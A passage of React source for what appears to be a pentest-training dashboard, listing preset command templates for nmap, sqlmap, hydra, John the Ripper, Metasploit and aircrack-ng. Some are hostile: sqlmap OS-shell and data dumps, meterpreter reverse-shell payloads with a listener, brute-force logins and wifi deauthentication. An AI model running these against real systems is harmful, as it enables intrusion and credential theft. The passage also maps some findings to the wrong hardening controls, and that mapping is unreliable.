import React, { useState, useEffect, useRef } from 'react';
import WelcomeScreen from './WelcomeScreen';
import { downloadReport } from './ReportGenerator';
import ThreatFeed from './ThreatFeed';
import AIAssistant from './AIAssistant';
import AIProviderSettings from './AIProvider';
import TelegramConnect, { sendTelegram, loadTelegramConfig, TG } from './TelegramConnect';
// import HelpFeedback from './HelpFeedback'; // reserved for future feedback widget
import InstallGuide from './InstallGuide';
import SandboxManager from './SandboxManager';
import HelpManual from './HelpManual';
// import ToolLauncher from './ToolLauncher'; // reserved for tool launcher panel
import CommandLibrary from './CommandLibrary';
import PentestPipeline from './PentestPipeline';

const TOOLS = [
  { id: 'hermes',     name: 'Hermes Agent',    icon: '🧠', cat: 'CORE',    color: '#00ff88', desc: 'Self-improving AI agent by Nous Research' },
  { id: 'nmap',       name: 'Nmap',             icon: '🔍', cat: 'RECON',   color: '#00cfff', desc: 'Network scanner & port mapper' },
  { id: 'wireshark',  name: 'Wireshark',        icon: '📡', cat: 'MONITOR', color: '#ff88cc', desc: 'Live packet capture & analysis' },
  { id: 'metasploit', name: 'Metasploit',       icon: '💣', cat: 'EXPLOIT', color: '#ff4466', desc: 'Full exploitation framework' },
  { id: 'sqlmap',     name: 'SQLMap',           icon: '🗄️', cat: 'EXPLOIT', color: '#ff4466', desc: 'Automated SQL injection' },
  { id: 'subfinder',  name: 'Subfinder',        icon: '🌐', cat: 'RECON',   color: '#00cfff', desc: 'Subdomain discovery' },
  { id: 'whatweb',    name: 'WhatWeb',          icon: '🕵️', cat: 'RECON',   color: '#00cfff', desc: 'Web tech fingerprinting' },
  { id: 'hydra',      name: 'Hydra',            icon: '🔓', cat: 'EXPLOIT', color: '#ff4466', desc: 'Password brute-force' },
  { id: 'burp',       name: 'Burp Suite',       icon: '🔥', cat: 'WEB',     color: '#ffaa00', desc: 'Web app security proxy' },
  { id: 'aircrack',   name: 'Aircrack-ng',      icon: '📶', cat: 'WIRELESS',color: '#bb88ff', desc: 'WiFi security auditing' },
  { id: 'john',       name: 'John the Ripper',  icon: '🔨', cat: 'EXPLOIT', color: '#ff4466', desc: 'Password cracking' },
  { id: 'cyberskills', name: 'Cyber Skills',    icon: '⚔️', cat: 'SKILLS',  color: '#00ff88', desc: '754 MITRE ATT&CK skills' },
  { id: 'webpentest', name: 'Web Pentest Skill',icon: '🕸️', cat: 'SKILLS',  color: '#00ff88', desc: 'Automated web pentesting' },
  { id: 'codeaudit',  name: 'Code Audit Skill', icon: '🔬', cat: 'SKILLS',  color: '#00ff88', desc: 'SAST scanning & auto-patching' },
];

// const CATS = ['ALL','CORE','RECON','EXPLOIT','WEB','WIRELESS','MONITOR','SKILLS']; // reserved for category filter
const STATUS = { PENDING:'PENDING', INSTALLING:'INSTALLING', INSTALLED:'INSTALLED', RUNNING:'RUNNING', FAILED:'FAILED' };

const BG='#080b14', BG2='#090d18', BG3='#0d1525', BORDER='#1a2840';

// ── Preset commands per tool (for tool panel) ──────────────
const TOOL_COMMANDS = {
  nmap: [
    { n:1,  label:'Quick Scan',         cmd: t=>`nmap -sV -F ${t}`,                        desc:'Fast version detect, top 100 ports', tag:'RECON'   },
    { n:2,  label:'Full Port Scan',      cmd: t=>`nmap -sV -p- ${t}`,                       desc:'All 65535 ports', tag:'RECON'   },
    { n:3,  label:'OS Detection',        cmd: t=>`nmap -O ${t}`,                             desc:'Detect operating system', tag:'RECON'   },
    { n:4,  label:'Vuln Scripts',        cmd: t=>`nmap -sV --script vuln ${t}`,             desc:'Run all vuln NSE scripts', tag:'VULN'   },
    { n:5,  label:'Aggressive Scan',     cmd: t=>`nmap -A -T4 ${t}`,                        desc:'OS+version+scripts+traceroute', tag:'RECON'   },
    { n:6,  label:'UDP Scan',            cmd: t=>`nmap -sU -T4 ${t}`,                       desc:'Top UDP ports', tag:'RECON'   },
    { n:7,  label:'Stealth SYN',         cmd: t=>`nmap -sS -T2 ${t}`,                       desc:'Half-open stealth scan', tag:'STEALTH' },
    { n:8,  label:'HTTP Scripts',        cmd: t=>`nmap --script http-enum ${t}`,            desc:'Enumerate web directories', tag:'WEB'    },
    { n:9,  label:'SMB Vuln',            cmd: t=>`nmap --script smb-vuln* ${t}`,            desc:'Check for EternalBlue etc.', tag:'VULN'   },
    { n:10, label:'SSL/TLS Check',       cmd: t=>`nmap --script ssl-enum-ciphers -p 443 ${t}`, desc:'Check cipher suites', tag:'CRYPTO' },
    { n:11, label:'DNS Brute',           cmd: t=>`nmap --script dns-brute ${t}`,            desc:'Brute-force DNS subdomains', tag:'RECON'  },
    { n:12, label:'Firewall Detect',     cmd: t=>`nmap -sA ${t}`,                           desc:'ACK scan for firewall rules', tag:'RECON'  },
    { n:13, label:'Ping Sweep',          cmd: t=>`nmap -sn ${t}`,                           desc:'Discover live hosts (no ports)', tag:'RECON' },
    { n:14, label:'Top 1000 Ports',      cmd: t=>`nmap --top-ports 1000 ${t}`,             desc:'Most common ports only', tag:'RECON'  },
    { n:15, label:'XML Output',          cmd: t=>`nmap -sV -oX scan.xml ${t}`,             desc:'Save results to XML', tag:'OUTPUT'  },
  ],
  sqlmap: [
    { n:1,  label:'Basic Test',          cmd: t=>`sqlmap -u "${t}" --batch`,                desc:'Auto-detect injection', tag:'SQL'  },
    { n:2,  label:'List Databases',      cmd: t=>`sqlmap -u "${t}" --dbs --batch`,          desc:'Enumerate all databases', tag:'SQL'  },
    { n:3,  label:'Get Tables',          cmd: t=>`sqlmap -u "${t}" --tables --batch`,       desc:'List tables in DB', tag:'SQL'  },
    { n:4,  label:'Dump Data',           cmd: t=>`sqlmap -u "${t}" --dump --batch`,         desc:'Extract all data', tag:'SQL'  },
    { n:5,  label:'POST Request',        cmd: t=>`sqlmap -u "${t}" --data="user=a&pass=b" --batch`, desc:'Test POST params', tag:'SQL' },
    { n:6,  label:'Cookie Auth',         cmd: t=>`sqlmap -u "${t}" --cookie="session=abc" --batch`, desc:'Inject via cookie', tag:'SQL' },
    { n:7,  label:'Level 5 Risk 3',      cmd: t=>`sqlmap -u "${t}" --level=5 --risk=3 --batch`, desc:'Maximum aggression', tag:'SQL' },
    { n:8,  label:'Time-based Blind',    cmd: t=>`sqlmap -u "${t}" --technique=T --batch`, desc:'Time delay detection', tag:'SQL'  },
    { n:9,  label:'WAF Bypass',          cmd: t=>`sqlmap -u "${t}" --tamper=between --batch`, desc:'Bypass Web App Firewall', tag:'BYPASS' },
    { n:10, label:'Crawl & Test',        cmd: t=>`sqlmap -u "${t}" --crawl=2 --batch`,     desc:'Spider and test all forms', tag:'SQL' },
    { n:11, label:'Get OS Shell',        cmd: t=>`sqlmap -u "${t}" --os-shell --batch`,    desc:'Interactive OS shell via SQLi', tag:'SHELL' },
    { n:12, label:'MySQL Specific',      cmd: t=>`sqlmap -u "${t}" --dbms=mysql --batch`,  desc:'Target MySQL only', tag:'SQL'   },
    { n:13, label:'Boolean Blind',       cmd: t=>`sqlmap -u "${t}" --technique=B --batch`, desc:'True/false inference attack', tag:'SQL' },
    { n:14, label:'Union Based',         cmd: t=>`sqlmap -u "${t}" --technique=U --batch`, desc:'UNION SELECT extraction', tag:'SQL' },
    { n:15, label:'Save Session',        cmd: t=>`sqlmap -u "${t}" --save=session.txt --batch`, desc:'Resume later with --resume', tag:'OUTPUT' },
  ],
  subfinder: [
    { n:1,  label:'Basic Discovery',     cmd: t=>`subfinder -d ${t}`,                      desc:'Find all subdomains', tag:'RECON'  },
    { n:2,  label:'All Sources',         cmd: t=>`subfinder -d ${t} -all`,                 desc:'Use all passive sources', tag:'RECON'  },
    { n:3,  label:'Save to File',        cmd: t=>`subfinder -d ${t} -o subs.txt`,          desc:'Write results to file', tag:'OUTPUT' },
    { n:4,  label:'With IPs',            cmd: t=>`subfinder -d ${t} -oI`,                  desc:'Include resolved IPs', tag:'RECON'  },
    { n:5,  label:'JSON Output',         cmd: t=>`subfinder -d ${t} -oJ`,                  desc:'Machine-readable output', tag:'OUTPUT' },
    { n:6,  label:'Verbose Mode',        cmd: t=>`subfinder -d ${t} -v`,                   desc:'Show source of each result', tag:'RECON'  },
    { n:7,  label:'Rate Limited',        cmd: t=>`subfinder -d ${t} -t 10`,                desc:'10 threads (gentle)', tag:'RECON'  },
    { n:8,  label:'Wildcard Filter',     cmd: t=>`subfinder -d ${t} -nW`,                  desc:'Remove wildcard results', tag:'RECON'  },
    { n:9,  label:'Specific Sources',    cmd: t=>`subfinder -d ${t} -sources shodan,censys`, desc:'Cherry-pick intel sources', tag:'RECON' },
    { n:10, label:'Pipe to httpx',       cmd: t=>`subfinder -d ${t} | httpx -silent`,      desc:'Check which subs are live', tag:'WEB'   },
    { n:11, label:'Multiple Domains',    cmd: t=>`subfinder -dL ${t}`,                     desc:'Read domains from file', tag:'RECON'  },
    { n:12, label:'Provider Config',     cmd: t=>`subfinder -d ${t} -provider-config ~/.config/subfinder/provider-config.yaml`, desc:'Use API keys', tag:'CONFIG' },
    { n:13, label:'Stats Mode',          cmd: t=>`subfinder -d ${t} -stats`,               desc:'Show source statistics', tag:'RECON'  },
    { n:14, label:'Recursive',           cmd: t=>`subfinder -d ${t} -recursive`,           desc:'Recurse into found subdomains', tag:'RECON' },
    { n:15, label:'Exclude Sources',     cmd: t=>`subfinder -d ${t} -exclude-sources virustotal`, desc:'Skip a source', tag:'RECON' },
  ],
  whatweb: [
    { n:1,  label:'Basic Fingerprint',   cmd: t=>`whatweb ${t}`,                           desc:'Identify web tech stack', tag:'RECON' },
    { n:2,  label:'Verbose',             cmd: t=>`whatweb -v ${t}`,                        desc:'Show all plugin details', tag:'RECON' },
    { n:3,  label:'Aggression 3',        cmd: t=>`whatweb -a 3 ${t}`,                      desc:'Aggressive — more requests', tag:'RECON' },
    { n:4,  label:'Aggression 4',        cmd: t=>`whatweb -a 4 ${t}`,                      desc:'Maximum requests (noisy)', tag:'RECON' },
    { n:5,  label:'JSON Output',         cmd: t=>`whatweb --log-json=out.json ${t}`,       desc:'Save results as JSON', tag:'OUTPUT' },
    { n:6,  label:'Follow Redirects',    cmd: t=>`whatweb --follow-redirect=always ${t}`,  desc:'Chase all 301/302', tag:'RECON' },
    { n:7,  label:'Custom Headers',      cmd: t=>`whatweb -H "X-Forwarded-For: 127.0.0.1" ${t}`, desc:'Spoof header', tag:'BYPASS' },
    { n:8,  label:'User-Agent Spoof',    cmd: t=>`whatweb -U "Googlebot/2.1" ${t}`,       desc:'Pretend to be Googlebot', tag:'STEALTH' },
    { n:9,  label:'Grep for CMS',        cmd: t=>`whatweb ${t} | grep -i cms`,             desc:'Filter for CMS results', tag:'RECON' },
    { n:10, label:'Scan List',           cmd: t=>`whatweb -i ${t}`,                        desc:'Read URLs from file', tag:'RECON' },
    { n:11, label:'No Error on 400',     cmd: t=>`whatweb --no-errors ${t}`,               desc:'Skip HTTP error pages', tag:'RECON' },
    { n:12, label:'Plugin List',         cmd: t=>`whatweb --list-plugins | grep -i ${t}`,  desc:'Find plugins matching name', tag:'INFO' },
    { n:13, label:'WordPress Check',     cmd: t=>`whatweb -p wordpress ${t}`,              desc:'Check for WordPress only', tag:'WEB' },
    { n:14, label:'HTTP Auth',           cmd: t=>`whatweb --user=admin:password ${t}`,     desc:'Authenticated scan', tag:'AUTH' },
    { n:15, label:'XML Output',          cmd: t=>`whatweb --log-xml=out.xml ${t}`,         desc:'XML format output', tag:'OUTPUT' },
  ],
  hydra: [
    { n:1,  label:'SSH Bruteforce',      cmd: t=>`hydra -L users.txt -P passwords.txt ssh://${t}`, desc:'Attack SSH login', tag:'AUTH' },
    { n:2,  label:'HTTP Login Form',     cmd: t=>`hydra -L users.txt -P passwords.txt ${t} http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"`, desc:'Web form attack', tag:'WEB' },
    { n:3,  label:'FTP Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt ftp://${t}`, desc:'Brute-force FTP', tag:'AUTH' },
    { n:4,  label:'RDP Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt rdp://${t}`, desc:'Remote Desktop Protocol', tag:'AUTH' },
    { n:5,  label:'SMB Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt smb://${t}`, desc:'Windows file share', tag:'AUTH' },
    { n:6,  label:'MySQL Attack',        cmd: t=>`hydra -L users.txt -P passwords.txt mysql://${t}`, desc:'Database login', tag:'AUTH' },
    { n:7,  label:'Single User',         cmd: t=>`hydra -l admin -P passwords.txt ssh://${t}`, desc:'Known username, test passwords', tag:'AUTH' },
    { n:8,  label:'4 Threads',           cmd: t=>`hydra -t 4 -L users.txt -P passwords.txt ssh://${t}`, desc:'Slow and quiet', tag:'STEALTH' },
    { n:9,  label:'32 Threads',          cmd: t=>`hydra -t 32 -L users.txt -P passwords.txt ssh://${t}`, desc:'Fast attack', tag:'AUTH' },
    { n:10, label:'Stop on Found',       cmd: t=>`hydra -f -L users.txt -P passwords.txt ssh://${t}`, desc:'Exit after first hit', tag:'AUTH' },
    { n:11, label:'Verbose Mode',        cmd: t=>`hydra -V -L users.txt -P passwords.txt ssh://${t}`, desc:'Show every attempt', tag:'AUTH' },
    { n:12, label:'SMTP Attack',         cmd: t=>`hydra -L users.txt -P passwords.txt smtp://${t}`, desc:'Email server', tag:'AUTH' },
    { n:13, label:'POP3 Attack',         cmd: t=>`hydra -L users.txt -P passwords.txt pop3://${t}`, desc:'Mail retrieval', tag:'AUTH' },
    { n:14, label:'Telnet Attack',       cmd: t=>`hydra -L users.txt -P passwords.txt telnet://${t}`, desc:'Legacy protocol', tag:'AUTH' },
    { n:15, label:'Save Output',         cmd: t=>`hydra -o results.txt -L users.txt -P passwords.txt ssh://${t}`, desc:'Write hits to file', tag:'OUTPUT' },
  ],
  john: [
    { n:1,  label:'Auto Crack',          cmd: t=>`john ${t}`,                              desc:'Auto-detect hash and crack', tag:'CRACK' },
    { n:2,  label:'Wordlist Attack',      cmd: t=>`john --wordlist=rockyou.txt ${t}`,       desc:'Use rockyou dictionary', tag:'CRACK' },
    { n:3,  label:'Show Cracked',        cmd: t=>`john --show ${t}`,                       desc:'Display recovered passwords', tag:'OUTPUT' },
    { n:4,  label:'MD5 Hashes',          cmd: t=>`john --format=md5crypt ${t}`,            desc:'Target MD5 specifically', tag:'CRACK' },
    { n:5,  label:'SHA-256 Hashes',      cmd: t=>`john --format=sha256crypt ${t}`,         desc:'SHA-256 cracking', tag:'CRACK' },
    { n:6,  label:'NTLM Hashes',         cmd: t=>`john --format=NT ${t}`,                  desc:'Windows password hashes', tag:'CRACK' },
    { n:7,  label:'Rules Mode',          cmd: t=>`john --wordlist=rockyou.txt --rules ${t}`, desc:'Apply mangling rules', tag:'CRACK' },
    { n:8,  label:'Incremental Mode',    cmd: t=>`john --incremental ${t}`,                desc:'Brute force all combos', tag:'CRACK' },
    { n:9,  label:'Single Mode',         cmd: t=>`john --single ${t}`,                     desc:'Use username as word basis', tag:'CRACK' },
    { n:10, label:'External Mode',       cmd: t=>`john --external=Double ${t}`,            desc:'Custom rules via C code', tag:'CRACK' },
    { n:11, label:'Session Name',        cmd: t=>`john --session=mysession ${t}`,          desc:'Named session, resume later', tag:'CONFIG' },
    { n:12, label:'Restore Session',     cmd: t=>`john --restore=mysession`,               desc:'Continue interrupted crack', tag:'CONFIG' },
    { n:13, label:'List Formats',        cmd: t=>`john --list=formats | grep -i ${t}`,     desc:'Find supported hash formats', tag:'INFO' },
    { n:14, label:'Test Speed',          cmd: t=>`john --test=0 --format=${t}`,            desc:'Benchmark a hash format', tag:'INFO' },
    { n:15, label:'Fork 4 CPUs',         cmd: t=>`john --fork=4 ${t}`,                     desc:'Multi-core parallelism', tag:'CRACK' },
  ],
  metasploit: [
    { n:1,  label:'Start Console',       cmd: t=>`msfconsole -q`,                          desc:'Launch Metasploit', tag:'CORE' },
    { n:2,  label:'DB Connect',          cmd: t=>`msfconsole -q -x "db_connect msf:msf@localhost/msf"`, desc:'Connect to PostgreSQL', tag:'CORE' },
    { n:3,  label:'Search Exploit',      cmd: t=>`msfconsole -q -x "search ${t}"`,         desc:'Find exploits for target', tag:'SEARCH' },
    { n:4,  label:'Port Scan',           cmd: t=>`msfconsole -q -x "use auxiliary/scanner/portscan/tcp; set RHOSTS ${t}; run"`, desc:'TCP port scan via MSF', tag:'RECON' },
    { n:5,  label:'SMB Scan',            cmd: t=>`msfconsole -q -x "use auxiliary/scanner/smb/smb_ms17_010; set RHOSTS ${t}; run"`, desc:'Check for EternalBlue', tag:'VULN' },
    { n:6,  label:'SSH Login Check',     cmd: t=>`msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; set RHOSTS ${t}; run"`, desc:'Test SSH credentials', tag:'AUTH' },
    { n:7,  label:'HTTP Version',        cmd: t=>`msfconsole -q -x "use auxiliary/scanner/http/http_version; set RHOSTS ${t}; run"`, desc:'Detect HTTP server', tag:'RECON' },
    { n:8,  label:'Meterpreter Payload', cmd: t=>`msfvenom -p windows/meterpreter/reverse_tcp LHOST=${t} LPORT=4444 -f exe`, desc:'Generate Windows payload', tag:'PAYLOAD' },
    { n:9,  label:'Linux Payload',       cmd: t=>`msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=${t} LPORT=4444 -f elf`, desc:'Generate Linux payload', tag:'PAYLOAD' },
    { n:10, label:'Start Listener',      cmd: t=>`msfconsole -q -x "use multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST ${t}; set LPORT 4444; run"`, desc:'Catch shell callbacks', tag:'CORE' },
    { n:11, label:'Nmap Import',         cmd: t=>`msfconsole -q -x "db_import ${t}"`,      desc:'Import Nmap XML scan', tag:'CORE' },
    { n:12, label:'Vuln Check',          cmd: t=>`msfconsole -q -x "vulns"`,               desc:'List known vulnerabilities', tag:'VULN' },
    { n:13, label:'Resource Script',     cmd: t=>`msfconsole -r ${t}`,                     desc:'Run automation script', tag:'CORE' },
    { n:14, label:'REST API',            cmd: t=>`msfconsole -q -x "load msgrpc Pass=${t}"`, desc:'Enable REST API', tag:'API' },
    { n:15, label:'Auto Exploit',        cmd: t=>`msfconsole -q -x "use post/multi/recon/local_exploit_suggester; set SESSION ${t}; run"`, desc:'Find local privesc', tag:'PRIVESC' },
  ],
  aircrack: [
    { n:1,  label:'Monitor Mode',        cmd: t=>`airmon-ng start ${t}`,                   desc:'Enable monitor mode on interface', tag:'SETUP' },
    { n:2,  label:'Capture All APs',     cmd: t=>`airodump-ng ${t}`,                       desc:'Scan for all nearby networks', tag:'RECON' },
    { n:3,  label:'Target Network',      cmd: t=>`airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture ${t}`, desc:'Capture specific AP', tag:'CAPTURE' },
    { n:4,  label:'Deauth Attack',       cmd: t=>`aireplay-ng --deauth 10 -a ${t} mon0`,  desc:'Kick clients to get handshake', tag:'ATTACK' },
    { n:5,  label:'Crack WPA',           cmd: t=>`aircrack-ng -w rockyou.txt ${t}`,        desc:'Crack WPA handshake', tag:'CRACK' },
    { n:6,  label:'Crack WEP',           cmd: t=>`aircrack-ng ${t}`,                       desc:'Crack WEP (statistical attack)', tag:'CRACK' },
    { n:7,  label:'Fake Auth',           cmd: t=>`aireplay-ng --fakeauth 0 -a ${t} mon0`, desc:'Associate with WEP AP', tag:'ATTACK' },
    { n:8,  label:'ARP Replay',          cmd: t=>`aireplay-ng --arpreplay -b ${t} mon0`,  desc:'Inject ARP for WEP IVs', tag:'ATTACK' },
    { n:9,  label:'PMKID Attack',        cmd: t=>`hcxdumptool -i ${t} --enable_status=1 -o pmkid.pcapng`, desc:'Capture PMKID (no handshake needed)', tag:'CRACK' },
    { n:10, label:'Convert PMKID',       cmd: t=>`hcxpcapngtool -o hash.txt ${t}`,        desc:'Convert for hashcat', tag:'CRACK' },
    { n:11, label:'Stop Monitor',        cmd: t=>`airmon-ng stop ${t}`,                    desc:'Restore normal mode', tag:'SETUP' },
    { n:12, label:'Inject Test',         cmd: t=>`aireplay-ng --test ${t}`,                desc:'Check injection support', tag:'SETUP' },
    { n:13, label:'Interactive Replay',  cmd: t=>`aireplay-ng --interactive -b ${t} mon0`, desc:'Manual packet selection', tag:'ATTACK' },
    { n:14, label:'WPA Handshake Check', cmd: t=>`aircrack-ng -J out ${t}`,               desc:'Convert cap to hashcat format', tag:'CRACK' },
    { n:15, label:'Check Interface',     cmd: t=>`iwconfig ${t}`,                          desc:'Show wireless interface info', tag:'INFO' },
  ],
};

export default function App() {
  // Welcome screen — show on first visit, skip if already welcomed
  const [welcomed, setWelcomed] = useState(() => localStorage.getItem('hermes_welcomed') === 'true');
  const [studentName, setStudentName] = useState(() => localStorage.getItem('hermes_student_name') || '');

  const [tools, setTools] = useState(() => TOOLS.map(t=>({...t,status:STATUS.PENDING,progress:0})));
  const [cat, setCat] = useState('ALL');
  const [activeTool, setActiveTool] = useState(null); // id of selected tool for tool panel
  const [toolTarget, setToolTarget] = useState('');
  const [toolOutput, setToolOutput] = useState({}); // { toolId: [lines] }
  const [toolCmdInput, setToolCmdInput] = useState('');
  const [toolRunning, setToolRunning] = useState({}); // { toolId: bool }
  const [, setToolRunStart] = useState({}); // { toolId: timestamp } — write-only timer tracking
  const [toolRunElapsed, setToolRunElapsed] = useState({}); // { toolId: seconds }
  const toolTimerRef = React.useRef({});
  const [scanResults, setScanResults] = useState([]); // saved scan result history
  const [selectedResult, setSelectedResult] = useState(null); // id of expanded result
  const [autoAI, setAutoAI] = useState(() => localStorage.getItem('hermes_autoai') !== 'false');
  const [autoTelegram, setAutoTelegram] = useState(() => localStorage.getItem('hermes_autotg') !== 'false');
  useState([]); // chainQueue — for recon chain, reserved for future use
  const [logs, setLogs] = useState(['[SYS] Hermes Cybersecurity Control Center initialised','[SYS] Ready — click Install to begin']);
  const [packets, setPackets] = useState([]);
  const [wireshark, setWireshark] = useState(false);
  const [showReport, setShowReport] = useState(false);
  const [reportFindings, setReportFindings] = useState([
    { title: 'Example: Open Port 22 (SSH)', severity: 'LOW', status:'Open', tool: 'Nmap', target: 'localhost', description: 'SSH port is open and accessible. Ensure key-based authentication is enforced.', recommendation: 'Disable password authentication. Use SSH keys only. Restrict access via firewall.', mitre: 'T1021.004 — Remote Services: SSH', impact:2, likelihood:2 },
  ]);
  const [engagementDetails, setEngagementDetails] = useState({ target: 'localhost', client: 'Internal', startDate: new Date().toISOString().split('T')[0], endDate: new Date().toISOString().split('T')[0], scope: 'localhost, 127.0.0.1', authorization: 'Self-authorized — testing own system' });
  const [newFinding, setNewFinding] = useState({ title:'', severity:'HIGH', status:'Open', tool:'Manual', target:'', description:'', evidence:'', recommendation:'', mitre:'', cvss:'', cve:'', impact:3, likelihood:2 });
  const [updateState, setUpdateState] = useState('idle'); // idle | checking | updating | done | error
  const [updateLog, setUpdateLog]   = useState([]);
  const [updateModal, setUpdateModal] = useState(false);
  const [lastUpdated, setLastUpdated] = useState(localStorage.getItem('hermes_last_update') || null);
  const [toast, setToast] = useState(null); // { msg, color }
  useState(false); // showAI — reserved for AI panel toggle
  const [updateAvailable, setUpdateAvailable] = useState(null); // { latestCommit, latestDate, changelog }
  const [updateBannerDismissed, setUpdateBannerDismissed] = useState(false);
  const [showAISettings, setShowAISettings] = useState(false);
  const [showTelegram, setShowTelegram] = useState(false);
  const [showHelp, setShowHelp] = useState(false);
  const [showInstall, setShowInstall] = useState(false);
  const [showThreatFeed, setShowThreatFeed] = useState(false);
  const [showSandbox, setShowSandbox] = useState(false);
  const [showConnection, setShowConnection] = useState(false);
  const [setupBannerDismissed, setSetupBannerDismissed] = useState(() => localStorage.getItem('hermes_setup_dismissed') === 'true');
  const [apisOnline, setApisOnline] = useState(null); // null=checking, true=ok, false=offline
  const [apiHost, setApiHost] = useState(() => localStorage.getItem('hermes_api_host') || 'http://127.0.0.1');
  const [apiHostInput, setApiHostInput] = useState(() => localStorage.getItem('hermes_api_host') || 'http://127.0.0.1');
  const [apiTestResult, setApiTestResult] = useState(null); // null | 'testing' | 'ok' | 'fail'
  const [aiPrompt, setAiPrompt] = useState(null);
  const [workTab, setWorkTab] = useState('jobs'); // 'jobs' | 'launcher' | 'ai'
  const [sidebarOpen, setSidebarOpen] = useState(false); // slide-out tool panel

  // ── Authorisation gate ────────────────────────────────────
  const [authConfirmed, setAuthConfirmed] = useState(() => localStorage.getItem('hermes_auth_ok') === 'true');
  const [showAuthModal, setShowAuthModal] = useState(false);
  const [authPendingAction, setAuthPendingAction] = useState(null); // fn to call after auth
  const [authTick1, setAuthTick1] = useState(false);
  const [authTick2, setAuthTick2] = useState(false);
  const requireAuth = (fn) => {
    if(authConfirmed){ fn(); return; }
    setAuthPendingAction(()=>fn);
    setShowAuthModal(true);
  };

  // ── ASD E8 Auto-Detect ───────────────────────────────────────
  // Uses browser APIs + heuristics to estimate current E8 maturity
  const runE8AutoDetect = () => {
    setShowE8(true);
    // Detection heuristics based on browser/environment signals
    const ua = navigator.userAgent || '';
    const isWindows = /Windows/.test(ua);
    const isMac = /Macintosh/.test(ua);
    const isLinux = /Linux/.test(ua);
    const isSecureCtx = window.isSecureContext; // HTTPS or localhost
    const _hasServiceWorker = 'serviceWorker' in navigator; // eslint-disable-line no-unused-vars
    const _hasCsp = !!document.querySelector('meta[http-equiv="Content-Security-Policy"]'); // eslint-disable-line no-unused-vars
    const _cookieSecure = !document.cookie.includes('HttpOnly=false'); // eslint-disable-line no-unused-vars
    const browserVer = (() => {
      const m = ua.match(/Chrome\/(\d+)/)||ua.match(/Firefox\/(\d+)/)||ua.match(/Safari\/(\d+)/);
      return m ? parseInt(m[1]) : 0;
    })();
    const browserUpToDate = browserVer > 100;

    // Score each control
    const detectedLevels = {
      patch_app: browserUpToDate ? 'Level 2' : 'Level 1',
      patch_os: isWindows ? 'Level 1' : isLinux ? 'Level 2' : 'Level 1',
      mfa: localStorage.getItem('hermes_mfa_enabled')==='true' ? 'Level 2' : 'Level 0',
      restrict_adm: 'Level 1', // Cannot detect from browser — flag for manual check
      app_control: isWindows ? 'Level 1' : 'Level 0',
      macro: 'Level 1', // Default assumption
      user_app_hard: isSecureCtx ? 'Level 2' : 'Level 1',
      backups: localStorage.getItem('hermes_backups_confirmed')==='true' ? 'Level 2' : 'Level 0',
    };

    const detectedNotes = {
      patch_app: `Browser: ${ua.split(' ').slice(-2).join(' ')} — ${browserUpToDate?'appears current':'may need update'}. Verify all apps are patched.`,
      patch_os: `Detected OS: ${isWindows?'Windows':isMac?'macOS':isLinux?'Linux':'Unknown'}. Confirm OS patch schedule is active.`,
      mfa: localStorage.getItem('hermes_mfa_enabled')==='true'?'MFA flag set in this app. Verify org-wide MFA on all internet-facing systems.':'No MFA detected for this application. Enable MFA for all internet-facing services.',
      restrict_adm: 'Cannot auto-detect from browser. Manually verify: admin accounts are separate from standard user accounts.',
      app_control: isWindows?'Windows detected — verify AppLocker or Windows Defender Application Control is configured.':'Verify application whitelisting is enforced (e.g. AppArmor on Linux, Gatekeeper on macOS).',
      macro: 'Cannot detect macro settings from browser. Manually verify: Microsoft Office macros are blocked or restricted to signed macros only.',
      user_app_hard: `Running in ${isSecureCtx?'secure context (HTTPS/localhost)':'non-secure context'}. Verify web browser hardening: extensions reviewed, JavaScript controlled.`,
      backups: localStorage.getItem('hermes_backups_confirmed')==='true'?'Backup flag confirmed. Verify backups are tested regularly (restore drill).':'No backup confirmation recorded. Confirm: daily backups, offline/offsite copy, tested restore.',
    };

    setE8Assessment(prev => {
      const updated = {...prev};
      Object.keys(detectedLevels).forEach(id => {
        // Only update if currently N/A or lower than detected
        const currentLvl = prev[id]?.level || 'N/A';
        const detectedLvl = detectedLevels[id];
        const order = ['N/A','Level 0','Level 1','Level 2','Level 3'];
        if(order.indexOf(detectedLvl) > order.indexOf(currentLvl)) {
          updated[id] = { level: detectedLvl, notes: detectedNotes[id] };
        } else if(currentLvl === 'N/A') {
          updated[id] = { level: detectedLvl, notes: detectedNotes[id] };
        } else {
          // Keep existing level, just append note if empty
          updated[id] = { ...prev[id], notes: prev[id]?.notes || detectedNotes[id] };
        }
      });
      return updated;
    });

    // Show notification
    const banner = document.createElement('div');
    banner.style.cssText = 'position:fixed;top:60px;right:20px;z-index:9999;background:#001a0a;border:1px solid #00ff88;color:#00ff88;padding:12px 20px;borderRadius:8px;fontFamily:monospace;fontSize:12px;';
    banner.textContent = '✅ E8 Auto-Detect complete — review suggested levels below';
    document.body.appendChild(banner);
    setTimeout(()=>banner.remove(), 4000);
  };

  // ── Finding explain tooltips ──────────────────────────────
  const FINDING_TIPS = {
    '22': { port:'22', service:'SSH', risk:'Brute force, credential stuffing', fix:'Disable password auth — use SSH keys only. Restrict to known IPs via firewall.', asd:'Essential Eight: Patch Applications — keep OpenSSH updated' },
    '80': { port:'80', service:'HTTP', risk:'Cleartext traffic, session hijacking, MITM', fix:'Redirect all HTTP to HTTPS. Enable HSTS.', asd:'Essential Eight: Configure Microsoft Office macro settings' },
    '443': { port:'443', service:'HTTPS', risk:'Weak cipher suites, expired certs', fix:'Use TLS 1.2+ only. Check cert expiry. Run ssl-enum-ciphers.', asd:'Essential Eight: Patch Applications' },
    '3000': { port:'3000', service:'Node.js App', risk:'Dev server exposed, no auth', fix:'Bind to localhost only. Put behind nginx/caddy with auth.', asd:'Essential Eight: Restrict admin privileges' },
    '3306': { port:'3306', service:'MySQL', risk:'Database exposed to network', fix:'Bind to 127.0.0.1 only. Never expose DB to internet.', asd:'Essential Eight: Restrict admin privileges' },
    '445': { port:'445', service:'SMB', risk:'EternalBlue, ransomware pivot', fix:'Disable SMBv1. Apply MS17-010 patch immediately.', asd:'Essential Eight: Patch Operating Systems — CRITICAL' },
    '21': { port:'21', service:'FTP', risk:'Cleartext credentials, anonymous login', fix:'Replace with SFTP/FTPS. Disable anonymous login.', asd:'Essential Eight: Patch Applications' },
